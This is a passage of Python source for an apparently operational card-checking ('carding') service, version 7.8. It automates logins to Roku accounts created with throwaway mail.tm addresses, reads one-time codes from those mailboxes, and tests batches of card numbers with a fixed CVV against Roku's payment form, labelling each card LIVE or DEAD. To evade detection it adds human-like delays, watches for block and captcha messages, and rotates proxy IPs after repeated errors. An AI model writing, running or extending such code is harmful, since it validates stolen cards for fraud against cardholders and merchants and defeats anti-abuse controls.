
        if not self._navigate_to_payment_page(page, account_info=account_info):
            logger.error("   ❌ No llegamos a payment")
            self._debug_shot(page, "nav_failed_final")
            return False

        if self._modal_is_open(page):
            logger.info("   ✅ Modal abierto tras navegar")
            return True

        self._debug_shot(page, "panel_before_open")
        if self._open_panel_any(page):
            self._debug_shot(page, "panel_opened_first_try")
            return True

        logger.warning("   ⚠️ Panel no abre → reload + retry")
        reload_ok = False
        try:
            page.reload(wait_until='domcontentloaded', timeout=15000)
            reload_ok = True
            self._human_delay(0.8, 1.5)
        except Exception as e:
            logger.warning(f"   ⚠️ Reload falló: {e}")

        if not reload_ok:
            logger.error("   ❌ Reload timeout → página muerta, abortando")
            return False

        if self._page_is_auth(page):
            if account_info and not self._ensure_login_after_reload(page, account_info):
                self._debug_shot(page, "panel_relogin_failed")
                return False
            if 'payment/account' not in page.url.lower():
                try:
                    page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                    self._human_delay(0.5, 1.0)
                except Exception:
                    pass
            if self._modal_is_open(page):
                logger.info("   ✅ Modal abierto tras relogin")
                return True

        if self._open_panel_any(page):
            self._debug_shot(page, "panel_opened_after_reload")
            return True

        logger.error("   ❌ Panel no abre tras reload+retry")
        self._debug_shot(page, "panel_failed_final")
        return False

    def _visible_text(self, page, pattern):
        try:
            loc = page.get_by_text(re.compile(pattern, re.IGNORECASE))
            cnt = loc.count()
            if cnt == 0:
                return False
            for i in range(min(cnt, 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_success_signal(self, page, card_last4):
        for pat in [
            r'se guard[óo] tu m[ée]todo de pago',
            r'm[ée]todo de pago guardado',
            r'payment method (?:was )?saved',
        ]:
            if self._visible_text(page, pat):
                return True
        try:
            loc = page.locator(f"text=/[•●○▪▫◾◽*]{{2,}}\\s*{re.escape(card_last4)}/")
            for i in range(min(loc.count(), 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_decline_signal(self, page):
        for pat in [
            r'no se puede validar tu informaci[oó]n de pago',
            r'comprueba los datos de tu tarjeta y vuelve a intentarlo',
            r'no se puede validar.{0,150}comprueba los datos',
        ]:
            if self._visible_text(page, pat):
                return True
        return False

    def _has_temp_error_signal(self, page):
        if self._has_decline_signal(page):
            return False
        for pat in [
            r'se produjo un error\.?\s*vuelve a intentarlo',
            r'se produjo un error',
            r'algo sali[oó] mal',
        ]:
            if self._visible_text(page, pat):
                return True
        try:
            alerts = page.locator('[role="alert"]')
            for i in range(min(alerts.count(), 3)):
                try:
                    if alerts.nth(i).is_visible(timeout=30):
                        txt = (alerts.nth(i).inner_text(timeout=100) or "").lower()
                        if 'se produjo un error' in txt or 'vuelve a intentarlo' in txt:
                            if 'no se puede validar' in txt:
                                return False
                            return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _detect_payment_result(self, page, card_last4, timeout=20):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4}...")
        self._human_delay(0.4, 0.8)
        start = time.time()
        while time.time() - start < timeout:
            if self._has_success_signal(page, card_last4):
                logger.info("   ✅ Éxito → LIVE")
                self._capture_result_state(page, card_last4, 'live')
                return 'LIVE', 'success_visible'
            if self._has_decline_signal(page):
                logger.warning("   ❌ Decline → DEAD")
                self._capture_result_state(page, card_last4, 'dead')
                return 'DEAD', 'decline_long_message'
            if self._has_temp_error_signal(page):
                logger.warning("   ⚠️ Error temporal → ERROR_TEMP")
                self._capture_result_state(page, card_last4, 'error_temp')
                return 'ERROR_TEMP', 'temp_short_error'
            time.sleep(0.3)
        logger.warning(f"   ⚠️ Sin señal en {timeout}s → UNKNOWN")
        self._capture_result_state(page, card_last4, 'unknown')
        return 'UNKNOWN', 'no_signal_timeout'

    def _click_save_button(self, page):
        for sel in ['button[data-cy*="submit" i]',
                    'button[data-cy*="save" i]',
                    'button[type="submit"]']:
            try:
                btn = page.locator(sel).first
                if btn.count() > 0 and btn.is_visible():
                    btn.click()
                    return True
            except Exception:
                continue
        for txt in ['Guardar', 'Continuar', 'Save', 'Agregar']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    return True
            except Exception:
                continue
        return False

    # ── LOGIN ────────────────────────────────────────────────
    def _detect_otp_prompt(self, page):
        """
        v7.8: selectores expandidos para Roku actual
        (data-cy verification, aria-label, placeholder, etc.)
        """
        for sel in [
            'input[autocomplete="one-time-code"]',
            'input[data-cy*="verification" i]',
            'input[data-cy*="verify" i]',
            'input[data-cy*="code" i]',
            'input[data-cy*="otp" i]',
            'input[data-testid*="code" i]',
            'input[name*="code" i]',
            'input[id*="code" i]',
            'input[name="otp"]',
            'input[name*="otp" i]',
            'input[id*="otp" i]',
            'input[aria-label*="código" i]',
            'input[aria-label*="code" i]',
            'input[aria-label*="verif" i]',
            'input[placeholder*="código" i]',
            'input[placeholder*="code" i]',
            'input[placeholder*="000000"]',
            'input[inputmode="numeric"]',
            'input[type="tel"][maxlength="6"]',
            'input[type="tel"][maxlength="4"]',
            'input[maxlength="6"][type="text"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    logger.info(f"   🔍 OTP input visible: {sel}")
                    return True
            except Exception:
                pass
        for kw in ['verification code', 'código de verificación',
                   'codigo de verificacion', 'enter the code',
                   'ingresa el código', 'código enviado',
                   'verifica tu identidad', "verify it's you",
                   'revisa tu correo', 'check your email',
                   'te enviamos un código', "we sent you a code",
                   "we've sent", 'we emailed you', 'te enviamos un correo',
                   'enter the 6-digit', 'ingresa el código de 6']:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE)).first
                if loc.count() > 0 and loc.is_visible():
                    logger.info(f"   🔍 OTP texto visible: '{kw}'")
                    return True
            except Exception:
                pass
        return False

    def _detect_otp_error(self, page):
        for pat in [r'c[oó]digo que ingresaste es incorrecto',
                    r'c[oó]digo es incorrecto', r'c[oó]digo incorrecto',
                    r'comprueba el c[oó]digo', r'c[oó]digo inv[áa]lido',
                    r'invalid code', r'incorrect code',
                    r'c[oó]digo ha expirado', r'code has expired',
                    r'c[oó]digo expirado']:
            if self._visible_text(page, pat):
                return True
        return False

    def _fill_otp(self, page, otp):
        for sel in [
            'input[autocomplete="one-time-code"]',
            'input[data-cy*="verification" i]',
            'input[data-cy*="verify" i]',
            'input[data-cy*="code" i]',
            'input[data-cy*="otp" i]',
            'input[data-testid*="code" i]',
            'input[name*="code" i]',
            'input[id*="code" i]',
            'input[name="otp"]',
            'input[aria-label*="código" i]',
            'input[aria-label*="code" i]',
            'input[placeholder*="código" i]',
            'input[placeholder*="code" i]',
            'input[inputmode="numeric"]',
            'input[type="tel"][maxlength="6"]',
            'input[maxlength="6"][type="text"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    loc.click()
                    loc.fill(otp)
                    # v7.8: notificar a React
                    try:
                        loc.dispatch_event("input")
                        loc.dispatch_event("change")
                    except Exception:
                        pass
                    logger.info("   ✅ OTP rellenado")
                    for txt in ['Verify', 'Verificar', 'Continue', 'Continuar',
                                'Submit', 'Enviar', 'Next', 'Siguiente']:
                        try:
                            btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                            if btn.count() > 0 and btn.first.is_visible():
                                btn.first.click()
                                return True
                        except Exception:
                            continue
                    try:
                        page.keyboard.press("Enter")
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        return False

    def _click_resend_code(self, page):
        for txt in ['Reenviar código', 'Reenviar el código', 'Resend code',
                    'Resend', 'Reenviar']:
            for role in ["button", "link"]:
                try:
                    btn = page.get_by_role(role, name=re.compile(txt, re.IGNORECASE)).first
                    if btn.count() > 0 and btn.is_visible():
                        btn.click()
                        self._human_delay(0.8, 1.5)
                        return True
                except Exception:
                    pass
        return False

    def _wait_login_outcome(self, page, email_client, timeout=150, initial_ignore_ids=None):
        """
        v7.8: detección de bloqueos DENTRO del loop (no solo 45s fail-fast).
        """
        start = time.time()
        otp_attempted = False
        otp_completed_at = None
        ignored_ids = set(initial_ignore_ids or [])
        otp_retry_count = 0
        MAX_OTP_RETRIES = 2
        last_log = 0
        NO_SIGNAL_FAIL_AT = 45

        logger.info(
            f"   ⏳ Esperando outcome de login "
            f"(max {timeout}s, fail-fast en {NO_SIGNAL_FAIL_AT}s sin señal)..."
        )

        while time.time() - start < timeout:
            elapsed = int(time.time() - start)

            if elapsed - last_log >= 10:
                try:
                    url_now = page.url
                except Exception:
                    url_now = "<dead>"
                logger.info(
                    f"   ⏳ [{elapsed}s] url={url_now[:75]} "
                    f"otp_attempted={otp_attempted}"
                )
                last_log = elapsed

            # v7.8: bloqueo detectado dentro del loop
            for pat in [
                r'unusual activity', r'actividad inusual',
                r'suspicious', r'sospechos',
                r'too many (?:attempts|requests)', r'demasiados intentos',
                r'tu sesi[oó]n ha expirado', r'session (?:has )?expired',
                r'captcha', r'robot', r'blocked', r'bloquead[oa]',
                r'try again later', r'intenta (?:de nuevo|m[áa]s tarde)',
            ]:
                try:
                    if self._visible_text(page, pat):
                        logger.error(f"   ❌ Bloqueo detectado: '{pat}'")
                        try:
                            self._debug_shot(page, f"login_blocked_{pat[:20]}")
                        except Exception:
                            pass
                        return False
                except Exception:
                    pass

            # fail-fast
            if (not otp_attempted and elapsed >= NO_SIGNAL_FAIL_AT):
                logger.error(
                    f"   ❌ {NO_SIGNAL_FAIL_AT}s sin señal de OTP ni redirect → abortar"
                )
                try:
                    self._debug_shot(page, f"login_failfast_{elapsed}s")
                except Exception:
                    pass
                return False

            try:
                cur = page.url.lower()
                if 'signin' not in cur and 'login' not in cur and 'otp' not in cur:
                    if 'my.roku.com' in cur:
                        logger.info(f"   ✅ Login OK → {page.url}")
                        return True
            except Exception:
                pass

            if not otp_attempted and self._detect_otp_prompt(page):
                logger.info("🔐 OTP detectado → esperando email...")
                otp_attempted = True
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    logger.error("   ❌ OTP no llegó")
                    try:
                        self._debug_shot(page, "otp_email_never_arrived")
                    except Exception:
                        pass
                    return False
                if not self._fill_otp(page, otp):
                    logger.error("   ❌ No se pudo rellenar OTP")
                    return False
                otp_completed_at = time.time()
                continue

            if otp_completed_at and self._detect_otp_error(page):
                if otp_retry_count >= MAX_OTP_RETRIES:
                    logger.error("   ❌ Máximo retries OTP")
                    return False
                logger.warning(
                    f"   🔄 OTP incorrecto, retry {otp_retry_count+1}/{MAX_OTP_RETRIES}"
                )
                ignored_ids.update(email_client.mark_all_seen())
                self._click_resend_code(page)
                otp, _ = email_client.wait_for_otp(timeout=OTP_WAIT, ignore_ids=ignored_ids)
                if not otp:
                    return False
                if not self._fill_otp(page, otp):
                    return False
                otp_completed_at = time.time()
                otp_retry_count += 1
                continue

            if otp_completed_at and (time.time() - otp_completed_at > POST_OTP_REDIRECT_WAIT):
                logger.error(f"   ❌ Roku NO redirigió tras {POST_OTP_REDIRECT_WAIT}s")
                try:
                    self._debug_shot(page, "post_otp_no_redirect")
                except Exception:
                    pass
                return False

            time.sleep(0.5)

        try:
            final_url = page.url
        except Exception:
            final_url = "<dead>"
        logger.error(f"   ❌ Timeout login ({timeout}s). URL: {final_url}")
        try:
            self._debug_shot(page, "login_timeout_final")
        except Exception:
            pass
        return False

    def _check_keep_logged_in(self, page):
        for txt in [r'mantener la sesi[oó]n iniciada',
                    r'keep me signed in', r'keep me logged in', r'recordarme']:
            try:
                label = page.get_by_text(re.compile(txt, re.IGNORECASE)).first
                if label.count() == 0 or not label.is_visible():
                    continue
                try:
                    inp = label.locator('xpath=ancestor-or-self::label').locator(
                        'input[type="checkbox"]').first
                    if inp.count() > 0:
                        if not inp.is_checked():
                            inp.check(force=True, timeout=2000)
                        return True
                except Exception:
                    pass
                try:
                    label.click(timeout=2000)
                    return True
                except Exception:
                    pass
            except Exception:
                continue
        return False

    # ═══════════════════════════════════════════════════════════════
    # v7.8: SUBMIT ROBUSTO (el fix principal)
    # ═══════════════════════════════════════════════════════════════
    def _submit_login_form(self, page):
        """
        Intenta disparar el submit del form de login con 5 estrategias:
        1. Botón por role (texto conocido)
        2. Botón por selector CSS
        3. Enter sobre el input password (dispara onKeyDown del form)
        4. Click force sobre botón aunque esté aria-disabled
        5. Fallback: form.submit() via JS (último recurso)
        
        Devuelve (submitted: bool, strategy: str)
        """
        # Snapshot ANTES de hacer click (clave para detectar cambio real)
        try:
            url_before = page.url
        except Exception:
            url_before = ""

        # ── Estrategia 1: botón por texto conocido ──
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión',
                    'Log In', 'Login', 'Continuar', 'Continue', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(f"^{txt}$", re.IGNORECASE))
                if btn.count() == 0:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() == 0:
                    continue
                b = btn.first
                if not b.is_visible():
                    continue
                # verificar disabled
                disabled = b.get_attribute("disabled")
                aria_dis = b.get_attribute("aria-disabled")
                if disabled is not None or aria_dis == "true":
                    logger.warning(
                        f"   ⚠️ Botón '{txt}' disabled (disabled={disabled}, aria={aria_dis})"
                    )
                    continue
                try:
                    b.click(timeout=3000)
                except Exception:
                    b.click(force=True, timeout=2000)
                logger.info(f"   ✅ Submit strategy-1 → '{txt}'")
                return True, f"role:{txt}"
            except Exception:
                continue

        # ── Estrategia 2: botón por CSS ──
        for sel in [
            'button[type="submit"]',
            'input[type="submit"]',
            'button[data-cy*="submit" i]',
            'button[data-cy*="signin" i]',
            'button[data-cy*="sign-in" i]',
            'form button:not([disabled])',
        ]:
            try:
                b = page.locator(sel).first
                if b.count() == 0 or not b.is_visible():
                    continue
                if b.get_attribute("disabled") is not None:
                    continue
                if b.get_attribute("aria-disabled") == "true":
                    continue
                try:
                    b.click(timeout=3000)
                except Exception:
                    b.click(force=True, timeout=2000)
                logger.info(f"   ✅ Submit strategy-2 → {sel}")
                return True, f"css:{sel}"
            except Exception:
                continue

        # ── Estrategia 3: Enter sobre password ──
        for sel in ['input#password', 'input[type="password"]', 'input[name="password"]']:
            try:
                pwd = page.locator(sel).first
                if pwd.count() > 0 and pwd.is_visible():
                    pwd.click()
                    self._human_delay(0.1, 0.2)
                    pwd.press("Enter")
                    logger.info("   ✅ Submit strategy-3 → Enter en password")
                    return True, "enter:password"
            except Exception:
                continue

        # ── Estrategia 4: force click incluso si parece disabled ──
        for txt in ['Sign In', 'Iniciar sesión', 'Iniciar Sesión', 'Log In', 'Login']:
            try:
                btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                if btn.count() == 0:
                    continue
                b = btn.first
                if not b.is_visible():
                    continue
                b.click(force=True, timeout=3000)
                logger.warning(f"   ⚠️ Submit strategy-4 (force) → '{txt}'")
                return True, f"force:{txt}"
            except Exception:
                continue

        # ── Estrategia 5: form.submit() vía JS (último recurso) ──
        try:
            submitted_js = page.evaluate("""
                () => {
                    const forms = document.querySelectorAll('form');
                    for (const f of forms) {
                        if (f.querySelector('input[type="password"]') ||
                            f.querySelector('input[type="email"]') ||
                            f.querySelector('input[name="email"]')) {
                            try {
                                f.requestSubmit ? f.requestSubmit() : f.submit();
                                return true;
                            } catch (e) {
                                return false;
                            }
                        }
                    }
                    return false;
                }
            """)
            if submitted_js:
                logger.warning("   ⚠️ Submit strategy-5 → form.requestSubmit() JS")
                return True, "js:form.submit"
        except Exception as e:
            logger.debug(f"form.submit JS failed: {e}")

        return False, "none"

    def login_existing_account(self, page, email, password, email_id, mailtm_password=None):
        """
        v7.8: submit robusto con 5 estrategias + url_at_submit ANTES del click.
        """
        email_client = MailTMEmail(
            email_id=email_id, email_addr=email, password=mailtm_password,
        )
        logger.info(f"🔑 Login → {email}")
        mark_result = {'ids': set()}
        mark_done = threading.Event()

        def _bg_mark():
            try:
                mark_result['ids'] = email_client.mark_all_seen()
            except Exception as e:
                logger.warning(f"⚠️ mark_all_seen bg: {e}")
            finally:
                mark_done.set()

        threading.Thread(target=_bg_mark, daemon=True).start()

        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=30000)
        except PlaywrightTimeout:
            pass
        logger.info("   ⏳ Esperando estado real...")
        state = self._wait_for_login_state(page, timeout_s=6)
        logger.info(f"   📊 Estado inicial: {state}")
        if state == 'logged_in':
            logger.info(f"   ✅ Ya había sesión → {page.url}")
            mark_done.wait(timeout=5)
            return True

        logger.info("   ⏳ Esperando input email...")
        email_loc = self._wait_for_input(page, [
            'input#email',
            'input[name="email"]',
            'input[type="email"]',
            'input[autocomplete="email"]',
            'input[name="username"]',
        ], timeout_s=15)
        if email_loc is None:
            self._debug_shot(page, "login_email_not_visible")
            logger.error("   ❌ Email input no apareció en 15s")
            return False

        if not self._force_fill(email_loc, email) or not self._verify_fill(email_loc, email):
            self._debug_shot(page, "login_email_fill_failed")
            logger.error("   ❌ No se pudo rellenar EMAIL")
            return False
        logger.info(f"   ✅ EMAIL = '{email_loc.input_value()}'")
        self._human_delay(0.15, 0.3)

        password_loc = self._wait_for_input(page, [
            'input#password', 'input[type="password"]', 'input[name="password"]',
        ], timeout_s=2)
        if password_loc is None:
            for txt in ['Next', 'Siguiente', 'Continue', 'Continuar']:
                try:
                    btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                    if btn.count() > 0 and btn.first.is_visible():
                        btn.first.click()
                        self._human_delay(0.5, 1.0)
                        break
                except Exception:
                    continue
            password_loc = self._wait_for_input(page, [
                'input#password', 'input[type="password"]', 'input[name="password"]',
            ], timeout_s=10)

        if password_loc is None:
            self._debug_shot(page, "login_password_not_visible")
            logger.error("   ❌ Password no apareció")
            return False

        if not self._force_fill(password_loc, password) or not self._verify_fill(password_loc, password):
            self._debug_shot(page, "login_password_fill_failed")
            logger.error("   ❌ No se pudo rellenar PASSWORD")
            return False
        logger.info("   ✅ PASSWORD OK")
        self._human_delay(0.15, 0.3)
        self._check_keep_logged_in(page)

        logger.info("📧 Recuperando lista de emails leídos...")
        mark_done.wait(timeout=15)
        initial_ignored = mark_result['ids']
        logger.info(f"📧 {len(initial_ignored)} mensajes ignorados")

        # 🔑 v7.8: SNAPSHOT ANTES del submit (bug crítico del v7.7)
        try:
            url_at_submit = page.url
        except Exception:
            url_at_submit = ""

        # 🔑 v7.8: submit robusto con 5 estrategias
        submitted, strategy = self._submit_login_form(page)
        if not submitted:
            self._debug_shot(page, "login_submit_FAILED_never_clicked")
            logger.error("   ❌ NINGUNA estrategia de submit funcionó (5 intentos)")
            return False

        clicked_btn_text = strategy
        # 🔑 screenshot INMEDIATO post-submit
        self._human_delay(0.5, 1.0)
        try:
            self._debug_shot(page, f"post_submit_{strategy[:30].replace(':', '_')}")
        except Exception:
            pass
        logger.info(f"   📸 Screenshot post-submit guardado (strategy={strategy})")

        # 🔑 Confirmar que el submit disparó ALGO
        post_submit_deadline = time.time() + 12
        submit_signal = None
        logger.info(f"   ⏳ Confirmando submit (max 12s)... url_antes={url_at_submit[:70]}")

        while time.time() < post_submit_deadline:
            try:
                # comparación CONTRA snapshot pre-submit
                if page.url != url_at_submit:
                    submit_signal = f"URL → {page.url[:80]}"
                    logger.info(f"   ✅ Submit confirmado: {submit_signal}")
                    break
                if self._detect_otp_prompt(page):
                    submit_signal = "OTP prompt visible"
                    logger.info(f"   ✅ Submit confirmado: {submit_signal}")
                    break
                # detección de bloqueo
                blocked = False
                for pat in [
                    r'unusual activity', r'actividad inusual',
                    r'try again later', r'intenta (?:de nuevo|m[áa]s tarde)',
                    r'suspicious', r'sospechos',
                    r'too many (?:attempts|requests)', r'demasiados intentos',
                    r'verif(?:y|icaci[oó]n) (?:required|needed)',
                    r'tu sesi[oó]n ha expirado', r'session (?:has )?expired',
                    r'captcha', r'robot', r'blocked', r'bloquead[oa]',
                ]:
                    if self._visible_text(page, pat):
                        submit_signal = f"block_message:{pat}"
                        logger.warning(f"   🚨 Bloqueo detectado: '{pat}'")
                        blocked = True
                        break
                if blocked:
                    break
            except Exception:
                pass
            time.sleep(0.3)

        if not submit_signal:
            logger.warning("   ⚠️ Submit sin señal directa en 12s — delegando a outcome loop")
            try:
                self._debug_shot(page, "post_submit_no_signal_12s")
            except Exception:
                pass
        elif submit_signal.startswith("block_message:"):
            logger.error(f"   ❌ Roku bloqueó el submit: {submit_signal}")
            return False

        return self._wait_login_outcome(
            page, email_client, timeout=OTP_WAIT + 30,
            initial_ignore_ids=initial_ignored,
        )

    # ── PAYMENT FLOW v7.8 ────────────────────────────────────
    def _process_payment(self, page, cards, account_info=None):
        PP = self.PAYMENT_PAUSE
        logger.info(f"💰 Iniciando pago ({len(cards)} tarjeta(s))...")
        self._last_result_screenshot = None

        if not self._ensure_modal_ready(page, account_info=account_info):
            logger.error("❌ No se pudo tener modal abierto")
            self._ensure_screenshot(page, "modal_open_failed")
            return [], 'panel_open_failed'

        has_live = False
        last_exp = None
        results = []
        close_reason = None

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number, exp_month, exp_year = parts[0], parts[1], parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]
            logger.info(f"   💳 Tarjeta {idx + 1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            final_reason = 'not_processed'

            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if not self._modal_is_open(page):
                        logger.info("   📂 Modal cerrado → reabriendo...")
                        if not self._ensure_modal_ready(page, account_info=account_info):
                            final_reason = 'panel_reopen_failed'
                            break
                        self._human_delay(PP * 0.5, PP)

                    if not self._fill_card_number_smart(page, card_number):
                        logger.warning("   ⚠️ Falló fill número")
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'fill_card_number_failed'
                        break

                    if exp_date != last_exp:
                        if self._fill_mui_input(
                            page, ['input#roku-pay-card-form-expiration'],
                            exp_date, "Fecha exp",
                        ):
                            last_exp = exp_date

                    self._fill_mui_input(
                        page, ['input#roku-pay-card-form-cvv'], FIXED_CVV, "CVV",
                    )
                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        if attempt < MAX_RETRIES_PER_CARD:
                            continue
                        final_reason = 'save_button_failed'
                        break

                    status, reason = self._detect_payment_result(page, card_last4, timeout=20)
                    final_result = status
                    final_reason = reason

                    if status == 'LIVE':
                        has_live = True
                        try:
                            self._close_modal_x(page)
                        except Exception:
                            pass
                        break

                    elif status == 'DEAD':
                        logger.info("   ℹ️ DEAD → modal queda abierto para siguiente tarjeta")
                        break

                    elif status == 'ERROR_TEMP':
                        logger.info("   ⚠️ ERROR_TEMP → cerrar modal, reload")
                        self._close_modal_x(page)
                        reload_ok = False
                        try:
                            page.reload(wait_until='domcontentloaded', timeout=15000)
                            reload_ok = True
                        except Exception as e:
                            logger.warning(f"   ⚠️ Reload falló: {e}")

                        if not reload_ok:
                            logger.error("   ❌ Reload timeout → página muerta, abortando sesión")
                            final_reason = 'reload_timeout_page_dead'
                            close_reason = 'reload_timeout_page_dead'
                            break

                        self._human_delay(0.6, 1.2)
                        if account_info and self._page_is_auth(page):
                            if not self._ensure_login_after_reload(page, account_info):
                                final_reason = 'relogin_failed'
                                break
                        if 'payment/account' not in page.url.lower():
                            try:
                                page.goto(ROKU_PAYMENT_URL, wait_until='domcontentloaded', timeout=20000)
                                self._human_delay(0.5, 1.0)
                            except Exception:
                                pass
                        break

                    else:  # UNKNOWN
                        break

                except Exception as e:
                    logger.error(f"   ❌ Error intento {attempt}: {e}")
                    try:
                        self._close_modal_x(page)
                    except Exception:
                        pass
                    if attempt >= MAX_RETRIES_PER_CARD:
                        final_reason = f'exception: {str(e)[:80]}'
                        break
                    continue

            results.append({
                'card': f"****{card_last4}", 'status': final_result, 'reason': final_reason,
            })
            logger.info(f"   📌 ****{card_last4} → {final_result} ({final_reason})")

            if final_result == 'ERROR_TEMP':
                self._consecutive_temp_errors += 1
                logger.warning(
                    f"   ⚠️ ERROR_TEMP consecutivos: "
                    f"{self._consecutive_temp_errors}/{MAX_CONSECUTIVE_TEMP_ERRORS}"
                )
                if self._consecutive_temp_errors >= MAX_CONSECUTIVE_TEMP_ERRORS:
                    close_reason = 'consecutive_temp_errors'
                    logger.warning(
                        f"🚪 {MAX_CONSECUTIVE_TEMP_ERRORS} ERROR_TEMP consecutivos "
                        f"→ cerrando sesión para rotar IP"
                    )
                    break
            else:
                if self._consecutive_temp_errors > 0:
                    logger.info(f"   ✅ Racha rota por {final_result}")
                self._consecutive_temp_errors = 0

            self._human_delay(PP * 0.5, PP)

        logger.info("=" * 60)
        for r in results:
            logger.info(f"   {r['card']} → {r['status']} ({r['reason']})")
        logger.info("=" * 60)

        if not self._last_result_screenshot:
            self._ensure_screenshot(page, close_reason or "batch_done_no_screenshot")
        return results, close_reason


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online", "version": "7.8", "mode": "checker-only",
        "headless": HEADLESS,
        "session_active": _worker_state['page'] is not None,
        "session_account": _worker_state['account_email'],
        "account_stats": account_store.stats(),
        "config": {
            "MAX_CONSECUTIVE_TEMP_ERRORS": MAX_CONSECUTIVE_TEMP_ERRORS,
            "MAX_RETRIES_PER_CARD": MAX_RETRIES_PER_CARD,
            "DEBUG_SCREENSHOTS_DIR": DEBUG_SCREENSHOTS_DIR,
        },
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online', 'version': '7.8', 'headless': HEADLESS,
        'session_active': _worker_state['page'] is not None,
        'session_account': _worker_state['account_email'],
        'account_stats': account_store.stats(),
        'proxy_enabled': PROXY_ENABLED,
        'proxy_host': PROXY_HOST if PROXY_ENABLED else None,
        'timestamp': datetime.now().isoformat(),
    })


@app.route('/api/proxy-test', methods=['GET'])
def proxy_test_endpoint():
    if not PROXY_ENABLED:
        return jsonify({'enabled': False, 'message': 'Proxy deshabilitado'})
    import requests as _requests
    proxy = _build_proxy_config()
    if not proxy:
        return jsonify({'enabled': False, 'error': 'config incompleta'}), 500
    proxy_url = f"http://{proxy['username']}:{proxy['password']}@{PROXY_HOST}:{PROXY_PORT}"
    proxies = {'http': proxy_url, 'https': proxy_url}
    try:
        r = _requests.get('http://httpbin.org/ip', proxies=proxies, timeout=20)
        return jsonify({
            'enabled': True,
            'server': proxy['server'],
            'username_masked': proxy['username'][:60] + '...',
            'ip_response': r.json(),
        })
    except Exception as e:
        return jsonify({'enabled': True, 'error': str(e)}), 500


@app.route('/api/session-status', methods=['GET'])
def session_status_endpoint():
    try:
        return jsonify(_submit_to_worker(_w_session_status, timeout=30))
    except Exception:
        return jsonify({'active': False, 'account': None,
                        'created_at': None, 'last_used_at': None})


@app.route('/api/end-session', methods=['POST'])
def end_session_endpoint():
    try:
        _submit_to_worker(_w_end_session, timeout=60)
    except Exception as e:
        logger.warning(f"end-session: {e}")
    return jsonify({
        'success': True, 'session_active': False,
        'message': 'Sesión cerrada',
        'stats': account_store.stats(),
    })


@app.route('/api/cancel-current', methods=['POST'])
def cancel_current_endpoint():
    logger.warning("🚫 cancel-current solicitado por el front")
    try:
        _submit_to_worker(_w_end_session, timeout=45)
    except Exception as e:
        logger.warning(f"cancel-current end-session: {e}")
        _kill_orphan_chromium(reason="cancel_current")
    return jsonify({
        'success': True,
        'message': 'Cancel sent — sesión cerrada o en proceso de cierre',
    })


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'active': False, 'processed': 0, 'success': 0, 'error': 0,
        'current': '', 'total': 0,
    })


@app.route('/api/accounts', methods=['GET'])
def list_accounts_endpoint():
    status = request.args.get('status')
    accounts = account_store.list_accounts(status) if status else account_store.list_accounts()
    return jsonify({'stats': account_store.stats(), 'accounts': accounts})


@app.route('/api/accounts/import', methods=['POST'])
def import_accounts_endpoint():
    if not SYNC_TOKEN:
        return jsonify({'error': 'SYNC_TOKEN no configurado'}), 500
    if request.headers.get('X-Sync-Token', '') != SYNC_TOKEN:
        return jsonify({'error': 'Token inválido'}), 401
    data = request.json or {}
    accounts = data.get('accounts', [])
    if not isinstance(accounts, list):
        return jsonify({'error': 'accounts debe ser lista'}), 400
    result = account_store.import_accounts(accounts)
    return jsonify({'success': True, **result})


@app.route('/api/accounts/export', methods=['GET'])
def export_accounts_endpoint():
    return jsonify(account_store.export_ready())


@app.route('/api/accounts/reset-in-use', methods=['POST'])
def reset_in_use_endpoint():
    return jsonify({'success': True, 'reset': account_store.reset_in_use()})


@app.route('/api/accounts/recover-stale', methods=['POST'])
def recover_stale_endpoint():
    data = request.json or {}
    n = account_store.recover_stale_in_use(minutes=int(data.get('minutes', 0)))
    return jsonify({'success': True, 'recovered': n, 'stats': account_store.stats()})


@app.route('/api/accounts/force-ready', methods=['POST'])
def force_ready_endpoint():
    data = request.json or {}
    email = data.get('email')
    if not email:
        return jsonify({'error': 'falta email'}), 400
    ok = account_store.force_ready(email)
    return jsonify({'success': ok, 'stats': account_store.stats()})


@app.route('/api/accounts/diagnose', methods=['GET'])
def diagnose_accounts_endpoint():
    try:
        all_accs = account_store.list_accounts()
        by_status = {}
        for a in all_accs:
            s = a.get('status', 'unknown')
            by_status[s] = by_status.get(s, 0) + 1
        return jsonify({
            'stats': account_store.stats(),
            'total_accounts': len(all_accs),
            'by_status': by_status,
        })
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/accounts/nuke-ready', methods=['POST'])
def nuke_ready_endpoint():
    try:
